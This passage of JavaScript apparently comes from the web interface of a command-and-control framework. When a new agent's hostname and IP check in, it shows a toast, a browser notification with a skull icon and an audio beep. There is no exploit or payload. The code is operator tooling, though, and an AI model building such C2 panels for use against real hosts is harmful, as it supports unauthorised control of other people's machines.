    const msg = `New agent online: ${hostname} (${ip})`;

    showToast(msg, 'success');

    // Browser notification
    if ('Notification' in window && Notification.permission === 'granted') {
        new Notification('C2 Framework', {
            body: msg,
            icon: 'data:image/svg+xml,' + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><circle cx="50" cy="50" r="45" fill="%236366f1"/><text x="50" y="68" font-size="50" text-anchor="middle" fill="white">☠</text></svg>')
        });
    }

    // Audio beep using Web Audio API
    try {
        const ctx = new (window.AudioContext || window.webkitAudioContext)();
        const osc = ctx.createOscillator();
        const gain = ctx.createGain();
        osc.connect(gain);
        gain.connect(ctx.destination);
        osc.frequency.value = 800;
        osc.type = 'sine';
        gain.gain.value = 0.15;
        osc.start();
        gain.gain.exponentialRampToValueAtTime(0.001, ctx.currentTime + 0.3);
        osc.stop(ctx.currentTime + 0.3);
    } catch (e) { /* Audio not available */ }
}
